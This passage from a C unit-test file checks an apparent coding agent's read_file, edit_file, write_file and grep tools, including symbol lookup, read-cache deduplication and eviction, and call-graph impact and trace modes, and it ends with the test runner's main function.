    const char bin_src[] = { 'i', 'n', 't', ' ', 'f', '(', ')', ' ', '{', 0, '}', '\n' };
    CHECK(write_whole_file(bin_p, bin_src, sizeof bin_src) == 0);

    /* Single symbol */
    cJSON *a = cJSON_CreateObject();
    cJSON_AddStringToObject(a, "path", py_p);
    cJSON_AddStringToObject(a, "symbol", "alpha");
    sbuf out; sb_init(&out);
    CHECK(tools_execute("read_file", a, &out) == TOOL_OK);
    CHECK(strstr(out.data, "[func alpha") && strstr(out.data, "return 10") && !strstr(out.data, "return 20"));
    sb_free(&out); cJSON_Delete(a);

    /* Comma-separated symbols */
    a = cJSON_CreateObject();
    cJSON_AddStringToObject(a, "path", py_p);
    cJSON_AddStringToObject(a, "symbol", "alpha, beta");
    sb_init(&out);
    CHECK(tools_execute("read_file", a, &out) == TOOL_OK);
    CHECK(strstr(out.data, "return 10") && strstr(out.data, "return 20") && !strstr(out.data, "return x * 2"));
    sb_free(&out); cJSON_Delete(a);

    /* Qualified Parent.name */
    a = cJSON_CreateObject();
    cJSON_AddStringToObject(a, "path", py_p);
    cJSON_AddStringToObject(a, "symbol", "Worker.run");
    sb_init(&out);
    CHECK(tools_execute("read_file", a, &out) == TOOL_OK);
    CHECK(strstr(out.data, "Worker.run") && strstr(out.data, "return x * 2"));
    sb_free(&out); cJSON_Delete(a);

    /* Missing symbol gives closest suggestion */
    a = cJSON_CreateObject();
    cJSON_AddStringToObject(a, "path", py_p);
    cJSON_AddStringToObject(a, "symbol", "alpha_hlpr");
    sb_init(&out);
    CHECK(tools_execute("read_file", a, &out) == TOOL_OK);
    CHECK(strstr(out.data, "not found") && strstr(out.data, "Closest:") && strstr(out.data, "alpha"));
    sb_free(&out); cJSON_Delete(a);

    /* Unsupported language returns error */
    a = cJSON_CreateObject();
    cJSON_AddStringToObject(a, "path", txt_p);
    cJSON_AddStringToObject(a, "symbol", "anything");
    sb_init(&out);
    CHECK(tools_execute("read_file", a, &out) == TOOL_ERROR);
    CHECK(strstr(out.data, "no symbols extracted"));
    sb_free(&out); cJSON_Delete(a);

    /* Binary file check still applies with symbol= */
    a = cJSON_CreateObject();
    cJSON_AddStringToObject(a, "path", bin_p);
    cJSON_AddStringToObject(a, "symbol", "f");
    sb_init(&out);
    CHECK(tools_execute("read_file", a, &out) == TOOL_ERROR && strstr(out.data, "binary"));
    sb_free(&out); cJSON_Delete(a);

    /* 3. Big file (>800L) outline hint points at symbol= and outline does NOT dedup offset/limit reads */
    char big_p[PATH_MAX];
    CHECK(snprintf(big_p, sizeof big_p, "%s/big.c", dir) < (int)sizeof big_p);
    sbuf bigb; sb_init(&bigb);
    for (int i = 0; i < 120; i++) {
        sb_printf(&bigb, "int fn_%03d(int v) {\n    int t = v + %d;\n    t *= 2;\n    t += 1;\n    t -= 3;\n    t ^= 5;\n    return t;\n}\n", i, i);
    }
    CHECK(write_whole_file(big_p, bigb.data, bigb.len) == 0);
    sb_free(&bigb);

    tools_read_cache_clear();
    a = cJSON_CreateObject(); cJSON_AddStringToObject(a, "path", big_p);
    sb_init(&out);
    CHECK(tools_execute("read_file", a, &out) == TOOL_OK);
    CHECK(strstr(out.data, "[outline of") && strstr(out.data, "symbol=\""));
    sb_free(&out);

    /* Symbol read after cached outline still returns symbol body (no aliasing) */
    cJSON_AddStringToObject(a, "symbol", "fn_050");
    sb_init(&out);
    CHECK(tools_execute("read_file", a, &out) == TOOL_OK);
    CHECK(strstr(out.data, "[func fn_050") && strstr(out.data, "v + 50") && !strstr(out.data, "already read earlier"));
    sb_free(&out); cJSON_Delete(a);

    /* Slice read after cached outline is NOT deduped by the outline */
    a = cJSON_CreateObject();
    cJSON_AddStringToObject(a, "path", big_p);
    cJSON_AddNumberToObject(a, "offset", 1);
    cJSON_AddNumberToObject(a, "limit", 60);
    sb_init(&out);
    CHECK(tools_execute("read_file", a, &out) == TOOL_OK);
    CHECK(strstr(out.data, "fn_000") && !strstr(out.data, "already read earlier"));
    sb_free(&out); cJSON_Delete(a);

    /* Contained sub-range inside cached slice IS deduped */
    a = cJSON_CreateObject();
    cJSON_AddStringToObject(a, "path", big_p);
    cJSON_AddNumberToObject(a, "offset", 10);
    cJSON_AddNumberToObject(a, "limit", 20);
    sb_init(&out);
    CHECK(tools_execute("read_file", a, &out) == TOOL_OK);
    CHECK(strstr(out.data, "already read earlier") && strstr(out.data, "inside previously read lines 1-60"));
    sb_free(&out); cJSON_Delete(a);

    /* Tiny 3-line peek inside cached 1-60 is NOT replaced by a ~200-byte stub */
    a = cJSON_CreateObject();
    cJSON_AddStringToObject(a, "path", big_p);
    cJSON_AddNumberToObject(a, "offset", 10);
    cJSON_AddNumberToObject(a, "limit", 3);
    sb_init(&out);
    CHECK(tools_execute("read_file", a, &out) == TOOL_OK);
    CHECK(strstr(out.data, "int t = v + 1;") && !strstr(out.data, "already read earlier"));
    sb_free(&out); cJSON_Delete(a);

    /* Sub-agent/worker isolation: disabling rf_cache returns full content instead of stub */
    bool prev_rf = tools_read_cache_enable(false);
    a = cJSON_CreateObject();
    cJSON_AddStringToObject(a, "path", big_p);
    cJSON_AddNumberToObject(a, "offset", 1);
    cJSON_AddNumberToObject(a, "limit", 60);
    sb_init(&out);
    CHECK(tools_execute("read_file", a, &out) == TOOL_OK);
    CHECK(strstr(out.data, "fn_000") && !strstr(out.data, "already read earlier"));
    sb_free(&out); cJSON_Delete(a);
    CHECK(tools_read_cache_enable(prev_rf) == false);

    /* Trimmed-result recovery: dropping the last cached entry allows contained re-reads */
    tools_read_cache_clear();
    a = cJSON_CreateObject();
    cJSON_AddStringToObject(a, "path", big_p);
    cJSON_AddNumberToObject(a, "offset", 1);
    cJSON_AddNumberToObject(a, "limit", 60);
    sb_init(&out);
    CHECK(tools_execute("read_file", a, &out) == TOOL_OK && strstr(out.data, "fn_000"));
    sb_free(&out); cJSON_Delete(a);
    tools_read_cache_drop_last();
    a = cJSON_CreateObject();
    cJSON_AddStringToObject(a, "path", big_p);
    cJSON_AddNumberToObject(a, "offset", 10);
    cJSON_AddNumberToObject(a, "limit", 20);
    sb_init(&out);
    CHECK(tools_execute("read_file", a, &out) == TOOL_OK);
    CHECK(strstr(out.data, "int t = v + 1;") && !strstr(out.data, "already read earlier"));
    sb_free(&out); cJSON_Delete(a);

    /* Partially overlapping range extending past cached end is NOT falsely deduped */
    a = cJSON_CreateObject();
    cJSON_AddStringToObject(a, "path", big_p);
    cJSON_AddNumberToObject(a, "offset", 50);
    cJSON_AddNumberToObject(a, "limit", 30);
    sb_init(&out);
    CHECK(tools_execute("read_file", a, &out) == TOOL_OK);
    CHECK(strstr(out.data, "fn_007") && !strstr(out.data, "already read earlier"));
    sb_free(&out); cJSON_Delete(a);

    /* 4. Per-path rf_cache eviction + lowered 1024-byte threshold */
    char fa[PATH_MAX], fb[PATH_MAX];
    CHECK(snprintf(fa, sizeof fa, "%s/file_a.c", dir) < (int)sizeof fa);
    CHECK(snprintf(fb, sizeof fb, "%s/file_b.c", dir) < (int)sizeof fb);
    sbuf sa, sb; sb_init(&sa); sb_init(&sb);
    /* ~1400 bytes each: between 1024 and 2048 bytes to verify lowered threshold */
    for (int i = 0; i < 45; i++) {
        sb_printf(&sa, "int a_line_%02d = %d; // alpha\n", i, i);
        sb_printf(&sb, "int b_line_%02d = %d; // bravo\n", i, i);
    }
    CHECK(sa.len >= 1024 && sa.len < 2048 && sb.len >= 1024 && sb.len < 2048);
    CHECK(write_whole_file(fa, sa.data, sa.len) == 0);
    CHECK(write_whole_file(fb, sb.data, sb.len) == 0);
    sb_free(&sa); sb_free(&sb);

    tools_read_cache_clear();
    a = cJSON_CreateObject(); cJSON_AddStringToObject(a, "path", fa);
    sb_init(&out); CHECK(tools_execute("read_file", a, &out) == TOOL_OK && strstr(out.data, "a_line_00")); sb_free(&out);
    /* Second read hits lowered 1024B cache */
    sb_init(&out); CHECK(tools_execute("read_file", a, &out) == TOOL_OK && strstr(out.data, "already read earlier")); sb_free(&out);
    cJSON_Delete(a);

    /* Contained-range with offset only (no limit) on fully cached small file */
    a = cJSON_CreateObject(); cJSON_AddStringToObject(a, "path", fa); cJSON_AddNumberToObject(a, "offset", 10);
    sb_init(&out); CHECK(tools_execute("read_file", a, &out) == TOOL_OK && strstr(out.data, "already read earlier") && strstr(out.data, "inside previously read lines 1-45")); sb_free(&out);
    cJSON_Delete(a);

    /* Cache file B too */
    a = cJSON_CreateObject(); cJSON_AddStringToObject(a, "path", fb);
    sb_init(&out); CHECK(tools_execute("read_file", a, &out) == TOOL_OK && strstr(out.data, "b_line_00")); sb_free(&out);
    cJSON_Delete(a);

    /* edit_file on A evicts A ONLY; B stays cached! */
    a = cJSON_CreateObject();
    cJSON_AddStringToObject(a, "path", fa);
    cJSON_AddStringToObject(a, "old_string", "a_line_00 = 0;");
    cJSON_AddStringToObject(a, "new_string", "a_line_00 = 777;");
    sb_init(&out); CHECK(tools_execute("edit_file", a, &out) == TOOL_OK); sb_free(&out); cJSON_Delete(a);

    a = cJSON_CreateObject(); cJSON_AddStringToObject(a, "path", fa);
    sb_init(&out); CHECK(tools_execute("read_file", a, &out) == TOOL_OK && strstr(out.data, "a_line_00 = 777") && !strstr(out.data, "already read earlier")); sb_free(&out);
    cJSON_Delete(a);
    a = cJSON_CreateObject(); cJSON_AddStringToObject(a, "path", fb);
    sb_init(&out); CHECK(tools_execute("read_file", a, &out) == TOOL_OK && strstr(out.data, "already read earlier")); sb_free(&out);
    cJSON_Delete(a);

    /* write_file on A evicts A ONLY; B stays cached! */
    sbuf sa2; sb_init(&sa2);
    for (int i = 0; i < 45; i++) sb_printf(&sa2, "int a_line_%02d = %d; // alpha2\n", i, i + 100);
    a = cJSON_CreateObject();
    cJSON_AddStringToObject(a, "path", fa);
    cJSON_AddStringToObject(a, "content", sa2.data);
    sb_init(&out); CHECK(tools_execute("write_file", a, &out) == TOOL_OK); sb_free(&out); cJSON_Delete(a);
    sb_free(&sa2);

    a = cJSON_CreateObject(); cJSON_AddStringToObject(a, "path", fa);
    sb_init(&out); CHECK(tools_execute("read_file", a, &out) == TOOL_OK && strstr(out.data, "alpha2") && !strstr(out.data, "already read earlier")); sb_free(&out);
    cJSON_Delete(a);
    a = cJSON_CreateObject(); cJSON_AddStringToObject(a, "path", fb);
    sb_init(&out); CHECK(tools_execute("read_file", a, &out) == TOOL_OK && strstr(out.data, "already read earlier")); sb_free(&out);
    cJSON_Delete(a);

    /* When index is off, read_file(symbol) and non-default grep(mode) are rejected */
    g_cfg.index = false;
    a = cJSON_CreateObject();
    cJSON_AddStringToObject(a, "path", py_p);
    cJSON_AddStringToObject(a, "symbol", "alpha");
    sb_init(&out);
    CHECK(tools_execute("read_file", a, &out) == TOOL_ERROR && strstr(out.data, "requires the repository index"));
    sb_free(&out); cJSON_Delete(a);

    a = cJSON_CreateObject();
    cJSON_AddStringToObject(a, "pattern", "alpha");
    cJSON_AddStringToObject(a, "path", py_p);
    cJSON_AddStringToObject(a, "mode", "count");
    sb_init(&out);
    CHECK(tools_execute("grep", a, &out) == TOOL_ERROR && strstr(out.data, "requires the repository index"));
    sb_free(&out); cJSON_Delete(a);

    a = cJSON_CreateObject();
    cJSON_AddStringToObject(a, "pattern", "alpha");
    cJSON_AddStringToObject(a, "path", py_p);
    cJSON_AddStringToObject(a, "mode", "impact");
    sb_init(&out);
    CHECK(tools_execute("grep", a, &out) == TOOL_ERROR && strstr(out.data, "requires the repository index"));
    sb_free(&out); cJSON_Delete(a);

    a = cJSON_CreateObject();
    cJSON_AddStringToObject(a, "pattern", "alpha");
    cJSON_AddStringToObject(a, "path", py_p);
    cJSON_AddStringToObject(a, "mode", "matches");
    sb_init(&out);
    CHECK(tools_execute("grep", a, &out) == TOOL_OK && strstr(out.data, "alpha"));
    sb_free(&out); cJSON_Delete(a);
    g_cfg.index = true;

    /* Batched read_file(symbol) with 3+ symbols caps each body at 55 lines / 2.5 KB and total at ~8 KB */
    char batch_p[PATH_MAX];
    CHECK(snprintf(batch_p, sizeof batch_p, "%s/batch.c", dir) < (int)sizeof batch_p);
    sbuf bb; sb_init(&bb);
    for (int sidx = 0; sidx < 4; sidx++) {
        sb_printf(&bb, "int big_fn_%d(int x) {\n", sidx);
        for (int li = 0; li < 80; li++)
            sb_printf(&bb, "    x += %d; /* body line %02d for padding to verify per-symbol cap */\n", li, li);
        sb_puts(&bb, "    return x;\n}\n\n");
    }
    CHECK(write_whole_file(batch_p, bb.data, bb.len) == 0);
    sb_free(&bb);

    a = cJSON_CreateObject();
    cJSON_AddStringToObject(a, "path", batch_p);
    cJSON_AddStringToObject(a, "symbol", "big_fn_0, big_fn_1, big_fn_2, big_fn_3");
    sb_init(&out);
    CHECK(tools_execute("read_file", a, &out) == TOOL_OK);
    CHECK(strstr(out.data, "[showing L") && strstr(out.data, "read_file offset="));
    CHECK(out.len <= 8192 + 128);
    sb_free(&out); cJSON_Delete(a);

    /* 5. grep mode="files", mode="count", mode="impact", mode="trace", invalid mode */
    char g1[PATH_MAX], g2[PATH_MAX], g3[PATH_MAX];
    CHECK(snprintf(g1, sizeof g1, "%s/one.c", dir) < (int)sizeof g1);
    CHECK(snprintf(g2, sizeof g2, "%s/many.c", dir) < (int)sizeof g2);
    CHECK(snprintf(g3, sizeof g3, "%s/zero.c", dir) < (int)sizeof g3);
    const char *g1s = "before\nNEEDLE_TOK 1\nafter\nline4\nline5\nline6\nline7\nline8\nline9\nNEEDLE_TOK 2\nend\n";
    const char *g2s = "NEEDLE_TOK a\nNEEDLE_TOK b\nNEEDLE_TOK c\nNEEDLE_TOK d\n";
    const char *g3s = "nothing here\n";
    CHECK(write_whole_file(g1, g1s, strlen(g1s)) == 0);
    CHECK(write_whole_file(g2, g2s, strlen(g2s)) == 0);
    CHECK(write_whole_file(g3, g3s, strlen(g3s)) == 0);

    /* mode="files" */
    a = cJSON_CreateObject();
    cJSON_AddStringToObject(a, "pattern", "NEEDLE_TOK");
    cJSON_AddStringToObject(a, "path", dir);
    cJSON_AddStringToObject(a, "mode", "files");
    sb_init(&out);
    CHECK(tools_execute("grep", a, &out) == TOOL_OK);
    CHECK(strstr(out.data, "one.c") && strstr(out.data, "many.c") && !strstr(out.data, "zero.c") && !strstr(out.data, ":1:"));
    sb_free(&out); cJSON_Delete(a);

    /* mode="files" groups files sharing a directory prefix compactly and keeps single/root files flat */
    {
        char d_deep[PATH_MAX], d_solo[PATH_MAX], d_sp[PATH_MAX], gf[PATH_MAX];
        CHECK(snprintf(d_deep, sizeof d_deep, "%s/a/b/c/d", dir) < (int)sizeof d_deep);
        CHECK(snprintf(d_solo, sizeof d_solo, "%s/a/b/solo", dir) < (int)sizeof d_solo);
        CHECK(snprintf(d_sp, sizeof d_sp, "%s/dir with space", dir) < (int)sizeof d_sp);
        mkdir_p(d_deep); mkdir_p(d_solo); mkdir_p(d_sp);
        const char *hit = "GROUPED_NEEDLE_TOK\n";
        CHECK(snprintf(gf, sizeof gf, "%s/Beta.java", d_deep) < (int)sizeof gf && write_whole_file(gf, hit, strlen(hit)) == 0);
        CHECK(snprintf(gf, sizeof gf, "%s/Alpha.java", d_deep) < (int)sizeof gf && write_whole_file(gf, hit, strlen(hit)) == 0);
        CHECK(snprintf(gf, sizeof gf, "%s/Gamma.java", d_deep) < (int)sizeof gf && write_whole_file(gf, hit, strlen(hit)) == 0);
        CHECK(snprintf(gf, sizeof gf, "%s/Only.java", d_solo) < (int)sizeof gf && write_whole_file(gf, hit, strlen(hit)) == 0);
        CHECK(snprintf(gf, sizeof gf, "%s/top.txt", dir) < (int)sizeof gf && write_whole_file(gf, hit, strlen(hit)) == 0);
        CHECK(snprintf(gf, sizeof gf, "%s/hit.c", d_sp) < (int)sizeof gf && write_whole_file(gf, hit, strlen(hit)) == 0);

        a = cJSON_CreateObject();
        cJSON_AddStringToObject(a, "pattern", "GROUPED_NEEDLE_TOK");
        cJSON_AddStringToObject(a, "path", dir);
        cJSON_AddStringToObject(a, "mode", "files");
        sb_init(&out);
        CHECK(tools_execute("grep", a, &out) == TOOL_OK);
        CHECK(strstr(out.data, "a/b/c/d/:\n  Alpha.java, Beta.java, Gamma.java\n") != NULL);
        CHECK(strstr(out.data, "a/b/solo/Only.java\n") != NULL);
        CHECK(strstr(out.data, "top.txt\n") != NULL);
        sb_free(&out); cJSON_Delete(a);

        /* Multi-path guard: non-existent path with whitespace returns clear single-path error */
        char bad_multi[PATH_MAX];
        CHECK(snprintf(bad_multi, sizeof bad_multi, "%s/a %s/b", dir, dir) < (int)sizeof bad_multi);
        a = cJSON_CreateObject();
        cJSON_AddStringToObject(a, "pattern", "GROUPED_NEEDLE_TOK");
        cJSON_AddStringToObject(a, "path", bad_multi);
        sb_init(&out);
        CHECK(tools_execute("grep", a, &out) == TOOL_ERROR);
        CHECK(strstr(out.data, "single file or directory") != NULL);
        sb_free(&out); cJSON_Delete(a);

        /* Existing directory containing spaces still searches normally */
        a = cJSON_CreateObject();
        cJSON_AddStringToObject(a, "pattern", "GROUPED_NEEDLE_TOK");
        cJSON_AddStringToObject(a, "path", d_sp);
        cJSON_AddStringToObject(a, "mode", "files");
        sb_init(&out);
        CHECK(tools_execute("grep", a, &out) == TOOL_OK);
        CHECK(strstr(out.data, "hit.c") != NULL);
        sb_free(&out); cJSON_Delete(a);
    }

    /* mode="count" sorted descending, zero excluded */
    a = cJSON_CreateObject();
    cJSON_AddStringToObject(a, "pattern", "NEEDLE_TOK");
    cJSON_AddStringToObject(a, "path", dir);
    cJSON_AddStringToObject(a, "mode", "count");
    sb_init(&out);
    CHECK(tools_execute("grep", a, &out) == TOOL_OK);
    const char *p_many = strstr(out.data, "many.c:4");
    const char *p_one = strstr(out.data, "one.c:2");
    CHECK(p_many && p_one && p_many < p_one && !strstr(out.data, "zero.c"));
    sb_free(&out); cJSON_Delete(a);

    /* mode="count" on single file with 0 matches reports No matches */
    a = cJSON_CreateObject();
    cJSON_AddStringToObject(a, "pattern", "NEEDLE_TOK");
    cJSON_AddStringToObject(a, "path", g3);
    cJSON_AddStringToObject(a, "mode", "count");
    sb_init(&out);
    CHECK(tools_execute("grep", a, &out) == TOOL_OK && strstr(out.data, "No matches"));
    sb_free(&out); cJSON_Delete(a);

    /* mode="count" on single file with matches reports path:count */
    a = cJSON_CreateObject();
    cJSON_AddStringToObject(a, "pattern", "NEEDLE_TOK");
    cJSON_AddStringToObject(a, "path", g2);
    cJSON_AddStringToObject(a, "mode", "count");
    sb_init(&out);
    CHECK(tools_execute("grep", a, &out) == TOOL_OK && strstr(out.data, "many.c:4"));
    sb_free(&out); cJSON_Delete(a);

    /* invalid mode errors cleanly */
    a = cJSON_CreateObject();
    cJSON_AddStringToObject(a, "pattern", "NEEDLE_TOK");
    cJSON_AddStringToObject(a, "mode", "bogus");
    sb_init(&out);
    CHECK(tools_execute("grep", a, &out) == TOOL_ERROR && strstr(out.data, "invalid grep mode"));
    sb_free(&out); cJSON_Delete(a);

    /* mode="trace" validation errors */
    a = cJSON_CreateObject();
    cJSON_AddStringToObject(a, "pattern", "no_arrow_here");
    cJSON_AddStringToObject(a, "mode", "trace");
    sb_init(&out);
    CHECK(tools_execute("grep", a, &out) == TOOL_ERROR && strstr(out.data, "from->to"));
    sb_free(&out); cJSON_Delete(a);

    a = cJSON_CreateObject();
    cJSON_AddStringToObject(a, "pattern", "entry->   ");
    cJSON_AddStringToObject(a, "mode", "trace");
    sb_init(&out);
    CHECK(tools_execute("grep", a, &out) == TOOL_ERROR && strstr(out.data, "non-empty"));
    sb_free(&out); cJSON_Delete(a);

    /* Isolated git-repo grep with mode="count", mode="impact", and mode="trace" */
    char gr_colon[PATH_MAX], gr_graph[PATH_MAX], gcmd[PATH_MAX + 64], old_cwd[PATH_MAX];
    CHECK(getcwd(old_cwd, sizeof old_cwd) != NULL);
    CHECK(snprintf(gr_colon, sizeof gr_colon, "%s/foo:12.c", dir) < (int)sizeof gr_colon);
    CHECK(snprintf(gr_graph, sizeof gr_graph, "%s/graph.c", dir) < (int)sizeof gr_graph);
    CHECK(write_whole_file(gr_colon, "NEEDLE_TOK x\nNEEDLE_TOK y\nNEEDLE_TOK z\n", 39) == 0);
    const char *graph_src =
        "int leaf_fn(int v) { return v + 1; }\n"
        "int mid_fn(int v) { return leaf_fn(v) * 2; }\n"
        "int top_fn(int v) { return mid_fn(v) - 3; }\n";
    CHECK(write_whole_file(gr_graph, graph_src, strlen(graph_src)) == 0);
    CHECK(snprintf(gcmd, sizeof gcmd, "git -C '%s' init -q", dir) < (int)sizeof gcmd);
    CHECK(system(gcmd) == 0);
    CHECK(chdir(dir) == 0);
    tools_index_set(NULL);
    a = cJSON_CreateObject();
    cJSON_AddStringToObject(a, "pattern", "NEEDLE_TOK");
    cJSON_AddStringToObject(a, "path", ".");
    cJSON_AddStringToObject(a, "include", "*.c");
    cJSON_AddStringToObject(a, "mode", "count");
    sb_init(&out);
    CHECK(tools_execute("grep", a, &out) == TOOL_OK);
    const char *pm2 = strstr(out.data, "many.c:4");
    const char *pc2 = strstr(out.data, "foo:12.c:3");
    const char *po2 = strstr(out.data, "one.c:2");
    CHECK(pm2 && pc2 && po2 && pm2 < pc2 && pc2 < po2);
    sb_free(&out); cJSON_Delete(a);

    /* mode="impact" traverses callers via lazy codeindex */
    a = cJSON_CreateObject();
    cJSON_AddStringToObject(a, "pattern", "  leaf_fn  ");
    cJSON_AddStringToObject(a, "mode", "impact");
    sb_init(&out);
    CHECK(tools_execute("grep", a, &out) == TOOL_OK);
    CHECK(strstr(out.data, "Impact of leaf_fn") && strstr(out.data, "mid_fn") && strstr(out.data, "top_fn"));
    sb_free(&out); cJSON_Delete(a);

    /* mode="trace" finds multi-hop path top_fn -> mid_fn -> leaf_fn */
    a = cJSON_CreateObject();
    cJSON_AddStringToObject(a, "pattern", "  top_fn -> leaf_fn  ");
    cJSON_AddStringToObject(a, "mode", "trace");
    sb_init(&out);
    CHECK(tools_execute("grep", a, &out) == TOOL_OK);
    CHECK(strstr(out.data, "top_fn") && strstr(out.data, "mid_fn") && strstr(out.data, "leaf_fn"));
    sb_free(&out); cJSON_Delete(a);

    tools_index_set(NULL);
    repo_index_clear_cache(".");
    CHECK(chdir(old_cwd) == 0);

    tools_read_cache_clear();
    g_cfg.index = prev_idx;
    g_cfg.mode = prev_mode;
    g_cfg.interactive = prev_inter;
    unlink(py_p); unlink(txt_p); unlink(bin_p); unlink(big_p); unlink(batch_p);
    unlink(fa); unlink(fb); unlink(g1); unlink(g2); unlink(g3); unlink(gr_colon); unlink(gr_graph);
    CHECK(snprintf(gcmd, sizeof gcmd, "rm -rf '%s/.git'", dir) < (int)sizeof gcmd);
    CHECK(system(gcmd) == 0);
    rmdir(dir);
}

int main(void) {
    signal(SIGPIPE, SIG_IGN);
    memset(&g_cfg, 0, sizeof g_cfg);
    g_cfg.temperature = -1; g_cfg.think = -1; g_cfg.max_iters = 10; g_cfg.interactive = false;
    struct { const char *name; void (*fn)(void); } tests[] = {
        { "sbuf", test_sbuf }, { "fd_write_all", test_fd_write_all }, { "util", test_util }, { "cmd head", test_cmd_head }, { "markdown", test_md }, { "highlight", test_highlight }, { "git branch", test_gitbranch },
        { "text_tool_calls", test_text_tool_calls }, { "tools", test_tools }, { "write preview", test_write_preview }, { "fold head", test_fold_head }, { "scrollback spill", test_sb_spill }, { "modes", test_modes },
        { "close button", test_close_x }, { "queue", test_queue }, { "skills", test_skills }, { "files", test_files }, { "http", test_http },
        { "web", test_web }, { "model_info", test_model_info }, { "transcript", test_transcript },
        { "config merge", test_config_merge }, { "effort", test_effort }, { "suggest", test_suggest }, { "advisor", test_advisor }, { "provider", test_provider }, { "cc stream", test_cc_stream }, { "hosts", test_hosts }, { "base64", test_base64 }, { "gzip round trip", test_gzip_round_trip }, { "gzip verdicts", test_gzip_judge }, { "gzip setting", test_gzip_setting }, { "service tier", test_service_tier }, { "orchestrate", test_orchestrate }, { "workflow", test_workflow }, { "goal", test_goal }, { "agent log", test_agent_log }, { "strip", test_strip }, { "paste", test_paste }, { "paste more", test_paste_more }, { "wellformed", test_wellformed }, { "copy key", test_copy_key }, { "notcurses pure", test_nc_pure }, { "ui security", test_ui_security_fixes }, { "word wrap", test_wrap }, { "menu rows", test_menu_rows }, { "themes", test_theme }, { "title", test_title }, { "worktree", test_worktree }, { "repo index", test_repo_index }, { "codeindex lib", test_codeindex_lib }, { "codeindex paths", test_codeindex_paths }, { "codeindex iso fixes", test_codeindex_iso_fixes }, { "codeindex dhp fixes", test_codeindex_dhp_fixes }, { "phase a tools", test_phase_a_tools }, { "tools hardening", test_tools_hardening }, { "net util fixes", test_net_util_fixes }, { "core fixes", test_core_fixes },
    };
    for (size_t i = 0; i < sizeof tests / sizeof *tests; i++) {
        int before = g_fail;
        fprintf(stderr, "test %-16s ", tests[i].name);
        tests[i].fn();
        fprintf(stderr, "%s\n", g_fail == before ? "ok" : "FAILED");
    }
    fprintf(stderr, "%d checks passed, %d failed\n", g_pass, g_fail);
    return g_fail ? 1 : 0;
}
